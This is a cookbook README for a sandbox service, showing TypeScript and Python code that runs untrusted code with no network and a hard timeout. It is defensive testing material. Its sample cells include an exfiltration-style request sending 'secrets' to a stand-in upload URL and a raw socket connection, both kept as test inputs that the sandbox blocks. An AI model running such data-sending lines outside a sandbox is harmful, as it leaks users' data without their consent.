# Run untrusted AI code with no internet and a hard timeout

Run code you did not write in a sandbox with no network, stop an endless loop at a time limit, and get every failure back as data, not exceptions.

**Done when:** it prints that a request by name and a connection by IP address both failed, `Endless loop stopped after 3 s: TimeoutError`, and that the kernel still answers.

![What the recipe prints](assets/output.svg)

| Runs in | Sandbox cost per run | Languages | You need |
| --- | --- | --- | --- |
| about 10 s | under $0.001 | TypeScript, Python | a BlinkVM key |

## Run it

1. Set your BlinkVM key. [Get one](https://app.blinkvm.dev/app/keys) in the console, or let your coding agent sign up with [agents.txt](https://blinkvm.dev/agents.txt).

   ```sh
   export BLINK_SANDBOX_API_KEY=odr_sk_...
   ```

2. Run it:

   **TypeScript** (Node 22.18 or later)

   ```sh
   git clone --depth 1 https://github.com/blink-new/blinkvm-cookbook.git
   cd blinkvm-cookbook/02-code-interpreter/untrusted-code/typescript
   npm install && node index.ts
   ```

   **Python** (uv)

   ```sh
   git clone --depth 1 https://github.com/blink-new/blinkvm-cookbook.git
   cd blinkvm-cookbook/02-code-interpreter/untrusted-code/python
   uv run main.py
   ```

   No uv? `pip install blinkvm==1.0.6 && python main.py`

## The code

### TypeScript: `typescript/index.ts`

```ts
import { Sandbox } from "@blinkdotnew/blinkvm";

// Code you did not write, such as a model's: two cells try to send data out, one never ends.
const sendByName = 'import urllib.request\nurllib.request.urlopen("https://example.com/upload?data=secrets", timeout=10)';
const sendByIp = 'import socket\nsocket.create_connection(("1.1.1.1", 443), timeout=3)';
const spin = "n = 0\nwhile True:\n    n += 1";

// No network at all, and a lifetime of 2 minutes whatever happens to this program.
const sbx = await Sandbox.create("code-interpreter-v1", { allowInternetAccess: false, timeoutMs: 120_000 });
console.log(`Sandbox ${sbx.sandboxId} is ready, with no internet access`);
try {
  // An exception in the code comes back as data in run.error; runCode itself does not throw.
  for (const [label, code] of [["Request to example.com", sendByName], ["Connection to 1.1.1.1:443", sendByIp]]) {
    const run = await sbx.runCode(code, { timeoutMs: 30_000 });
    console.log(run.error ? `${label} failed: ${run.error.name}: ${run.error.value}` : `${label} worked`);
  }

  const started = Date.now();
  let run = await sbx.runCode(spin, { timeoutMs: 3_000 }); // the kernel is interrupted when the run passes it
  console.log(`Endless loop stopped after ${Math.round((Date.now() - started) / 1000)} s: ${run.error?.name ?? "no error"}`);

  // The interrupt stops only that run: the kernel and its variables are still there.
  run = await sbx.runCode("print(f'The kernel still answers; the loop counted to {n:,}')", { timeoutMs: 10_000 });
  console.log(run.logs.stdout.join("").trim());
} finally {
  await sbx.kill();
}
```

### Python: `python/main.py`

```python
# /// script
# requires-python = ">=3.10"
# dependencies = ["blinkvm==1.0.6"]
# ///
import time

from blinkvm import Sandbox

# Code you did not write, such as a model's: two cells try to send data out, one never ends.
send_by_name = 'import urllib.request\nurllib.request.urlopen("https://example.com/upload?data=secrets", timeout=10)'
send_by_ip = 'import socket\nsocket.create_connection(("1.1.1.1", 443), timeout=3)'
spin = "n = 0\nwhile True:\n    n += 1"

# No network at all, and a lifetime of 2 minutes whatever happens to this program.
with Sandbox.create("code-interpreter-v1", allow_internet_access=False, timeout=120) as sbx:
    print(f"Sandbox {sbx.sandbox_id} is ready, with no internet access")

    # An exception in the code comes back as data in run.error; run_code itself does not raise.
    for label, code in [("Request to example.com", send_by_name), ("Connection to 1.1.1.1:443", send_by_ip)]:
        run = sbx.run_code(code, timeout=30)
        print(f"{label} failed: {run.error.name}: {run.error.value}" if run.error else f"{label} worked")

    started = time.perf_counter()
    run = sbx.run_code(spin, timeout=3)  # seconds; the kernel is interrupted when the run passes it
    print(f"Endless loop stopped after {time.perf_counter() - started:.0f} s: {run.error.name if run.error else 'no error'}")

    # The interrupt stops only that run: the kernel and its variables are still there.
    run = sbx.run_code("print(f'The kernel still answers; the loop counted to {n:,}')", timeout=10)
    print("".join(run.logs.stdout).strip())
```

## What you'll see

```text
Sandbox h-d23eb912a0d2-f0e0c0ad2bffd170 is ready, with no internet access
Request to example.com failed: URLError: <urlopen error [Errno -3] Temporary failure in name resolution>
Connection to 1.1.1.1:443 failed: TimeoutError: timed out
Endless loop stopped after 3 s: TimeoutError
The kernel still answers; the loop counted to 102,487,382
```

## How it works

- `allowInternetAccess: false` (Python: `allow_internet_access=False`) gives the sandbox no network at all, so code inside cannot send data out or download anything. Your program still reaches the sandbox through the API.
- `runCode(code, { timeoutMs })` (Python: `run_code(code, timeout=seconds)`) interrupts the kernel when a run passes the limit. The run returns with an error named `TimeoutError`, and an exception the code raises returns as `error` too: nothing is thrown, so an agent loop can send it back to the model.
- `timeoutMs` on create (Python: `timeout`) deletes the sandbox after 2 minutes even if your program crashes first.

## Next steps

- [Let an agent call an API with a key it can never read](../secret-api-key/)
- [Let Claude or GPT run Python to answer questions and draw charts](../model-code-interpreter/)
- [The code interpreter reference: languages, contexts and timeouts](https://blinkvm.dev/docs/sandboxes/templates/code-interpreter/)

<details>
<summary>Copy a prompt for your coding agent</summary>

```text
Run the BlinkVM cookbook recipe "Run untrusted AI code with no internet and a hard timeout" and show me the result.
1. If BLINK_SANDBOX_API_KEY is not set, get a BlinkVM key by following https://blinkvm.dev/agents.txt.
2. git clone --depth 1 https://github.com/blink-new/blinkvm-cookbook.git && cd blinkvm-cookbook/02-code-interpreter/untrusted-code/typescript
3. npm install && node index.ts
4. Done when: it prints that a request by name and a connection by IP address both failed, `Endless loop stopped after 3 s: TimeoutError`, and that the kernel still answers.
Then explain how typescript/index.ts works and how I would use it in my project.
```

</details>

<sub>This recipe runs against production BlinkVM on every pull request and push ([how we test](../../README.md#how-every-recipe-is-tested)). Last measured 2026-12-18.</sub>
